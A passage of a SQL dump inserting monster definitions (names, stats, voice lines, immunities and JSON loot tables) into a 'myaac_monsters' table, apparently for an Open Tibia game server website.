(12978, 0, 'Ironhook Corsair', 0, 165000, 250000, 125, 1, '[\"Give up!\",\"Hiyaa\",\"Plundeeeeer!\"]', '[\"drown\",\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"6097;6102;6098;6099;6100\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12979, 0, 'Scourgejaw', 0, 165000, 250000, 125, 1, '[\"Give up!\",\"Hiyaa\",\"Plundeeeeer!\"]', '[\"drown\",\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"6097;6102;6098;6099;6100\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12980, 0, 'Stormy Seadevil', 0, 165000, 250000, 125, 1, '[\"Give up!\",\"Hiyaa\",\"Plundeeeeer!\"]', '[\"drown\",\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"6097;6102;6098;6099;6100\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12981, 0, 'Lord Heskel', 0, 80000000, 65000000, 165, 0, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12982, 0, 'Blackbeard the Ruthless', 0, 20000000, 50000000, 340, 1, '[\"Give up!\",\"Hiyaa\",\"Plundeeeeer!\"]', '[\"drown\",\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"6101\",\"count\":\"1\",\"chance\":\"4000\"}]', NULL),
(12983, 0, 'Grove Keeper', 0, 45000, 45000, 150, 0, '[]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"27634\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12984, 0, 'Lizard Sentinel', 0, 104000, 130000, 100, 0, '[\"Tssss!\",\"Sssssilence!\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"5881\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12985, 0, 'Lizard Snakecharmer', 0, 104000, 130000, 100, 0, '[\"I ssssmell warm blood!\",\"Shhhhhhhh\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"5881\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12986, 0, 'Lizard High Guard', 0, 700000, 5000000, 115, 0, '[\"Hizzzzzzz!\",\"To armzzzz!\",\"Engage zze aggrezzor!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12987, 0, 'Panda', 300, 23, 80, 1, 0, '[\"Grrrr\",\"Groar\"]', '[\"earth\"]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":2666,\"count\":\"4\",\"chance\":\"70500\"},{\"id\":2671,\"count\":\"2\",\"chance\":\"39000\"}]', NULL),
(12988, 0, 'Quara Predator', 0, 52000, 57000, 365, 0, '[\"Rrrah!\",\"Rraaar!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"15\",\"chance\":\"65000\"},{\"id\":\"5895\",\"count\":\"1\",\"chance\":\"3500\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12989, 0, 'Quara Constrictor', 0, 52000, 57000, 365, 0, '[\"Gaaahhh!\",\"Gluh! Gluh!\",\"Tssss!\",\"Boohaa!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"15\",\"chance\":\"65000\"},{\"id\":\"5895\",\"count\":\"1\",\"chance\":\"3500\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12990, 0, 'Quara Mantassin', 0, 52000, 57000, 365, 0, '[\"Zuerk Pachak!\",\"Shrrrr\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"15\",\"chance\":\"65000\"},{\"id\":\"5895\",\"count\":\"1\",\"chance\":\"3500\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12991, 0, 'Quara Hydromancer', 0, 52000, 57000, 365, 0, '[\"Qua hah tsh!\",\"Teech tsha tshul!\",\"Quara tsha Fach!\",\"Tssssha Quara!\",\"Blubber.\",\"Blup.\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"15\",\"chance\":\"65000\"},{\"id\":\"5895\",\"count\":\"1\",\"chance\":\"3500\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12992, 0, 'Quara Pincher Scout', 0, 250000, 450000, 115, 0, '[\"Clank clank!\",\"Clap!\",\"Crrrk! Crrrk!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"6\",\"chance\":\"30000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"8000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"5895\",\"count\":\"3\",\"chance\":\"10000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"6000\"},{\"id\":\"11241;15545\",\"count\":\"1\",\"chance\":\"8000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"7000\"}]', NULL),
(12993, 0, 'Alptramun', 0, 57000, 80000, 90, 0, '[\"Death!\",\"Come a little closer!\",\"The end is near!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"6500\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12994, 0, 'Bloodback', 0, 250000, 450000, 115, 1, '[\"Death!\",\"Come a little closer!\",\"The end is near!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"6\",\"chance\":\"30000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"8000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"11241\",\"count\":\"1\",\"chance\":\"8000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"7000\"}]', NULL),
(12995, 0, 'Elder Bonelord', 305, 142000, 110000, 200, 0, '[\"Let me take a look at you!\",\"Inferior creatures, bow before my power!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"26168\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"5898\",\"count\":\"1\",\"chance\":\"100\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL);
INSERT INTO `myaac_monsters` (`id`, `hidden`, `name`, `mana`, `exp`, `health`, `speed_lvl`, `use_haste`, `voices`, `immunities`, `elements`, `summonable`, `convinceable`, `pushable`, `canpushitems`, `canwalkonenergy`, `canwalkonpoison`, `canwalkonfire`, `runonhealth`, `hostile`, `attackable`, `rewardboss`, `defense`, `armor`, `canpushcreatures`, `race`, `loot`, `summons`) VALUES
(12996, 0, 'The Evil Eye', 0, 600000, 2000000, 315, 0, '[\"Inferior creatures, bow before my power!\"]', '[\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"7000\"},{\"id\":\"26168\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"5898\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"15000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"10000\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"6000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41241;41197;40852;41046;41048;28663;27730\",\"count\":\"1\",\"chance\":\"50000\"}]', NULL),
(12997, 0, 'Lacewing Moth', 0, 75000, 105000, 205, 1, '[]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12998, 0, 'Loricate Orger', 0, 56000, 80000, 140, 0, '[\"im the Orger !\",\"Bohahahahaha!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12999, 0, 'Braindeath', 0, 142000, 130000, 150, 1, '[\"You have disturbed my thoughts!\",\"Let me turn you into something more useful!\",\"Let me taste your brain!\",\"You will be punished!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"5898\",\"count\":\"1\",\"chance\":\"200\"},{\"id\":\"26168\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"6087\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13000, 0, 'Fangmire', 0, 700000, 7800000, 115, 1, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"100000\"},{\"id\":\"9931;12607\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"27630\",\"count\":\"1\",\"chance\":\"10000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"41197;15434;25523;41046;8926;2131;7410;40351;41044;41045;6433;10554;15407;13559;22397;22396;28999;46139;46137;46137\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(13001, 0, 'Mercenary', 305, 142000, 110000, 200, 0, '[\"Let\'s have a fight!\",\"Welcome to my battleground.\",\"Have you seen princess Lumelia?\",\"I will sing a tune at your grave.\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"37460\",\"count\":\"1\",\"chance\":\"300\"}]', NULL),
(13002, 0, 'Mercenary Ranger', 0, 142000, 102000, 85, 0, '[\"Here it goes!\",\"Stand for my arrow.\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"6088\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13003, 0, 'Malofur Mangrinder', 0, 142000, 180000, 150, 1, '[\"You are looking a bit feverish!\",\"You don\'t look that good!\",\"Hachoo!\",\"Cough Cough\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"23569\",\"count\":\"1\",\"chance\":\"200\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"6090\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13004, 0, 'Ogre Sage', 0, 56000, 180000, 125, 0, '[]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"23568\",\"count\":\"1\",\"chance\":\"200\"},{\"id\":\"6089\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13005, 0, 'Savage King', 0, 700000, 7000000, 115, 1, '[]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13006, 0, 'Cursed Ape', 0, 170000, 150000, 125, 0, '[]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"23563\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13007, 0, 'Shadowfang Alpha', 0, 700000, 7800000, 115, 1, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"100000\"},{\"id\":\"9931;12607\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"33986\",\"count\":\"1\",\"chance\":\"10000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"41197;15434;25523;41046;8926;2131;7410;40351;41044;41045;6433;10554;15407;13559;22397;22396;28999;46139;46137;46137\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(13008, 0, 'Hibernal Moth', 0, 150000, 800000, 265, 1, '[]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13009, 0, 'Alpha Ape', 0, 600000, 2000000, 215, 0, '[\"Hizzzzzz!\",\"For ze emperor!\",\"You will die zhouzandz deazhz!\"]', '[\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"7000\"},{\"id\":\"11401\",\"count\":\"1\",\"chance\":\"800\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"15000\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"10000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41241;41197;40852;41046;41048;28663;27730\",\"count\":\"1\",\"chance\":\"50000\"}]', NULL),
(13010, 0, 'Cunning Hyaena', 305, 125000, 110000, 200, 0, '[\"Let\'s have a fight!\",\"Welcome to my battleground.\",\"Have you seen princess Lumelia?\",\"I will sing a tune at your grave.\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13011, 0, 'Manta Ray', 0, 500000, 2500000, 790, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"15545\",\"count\":\"1\",\"chance\":\"5000\"}]', NULL),
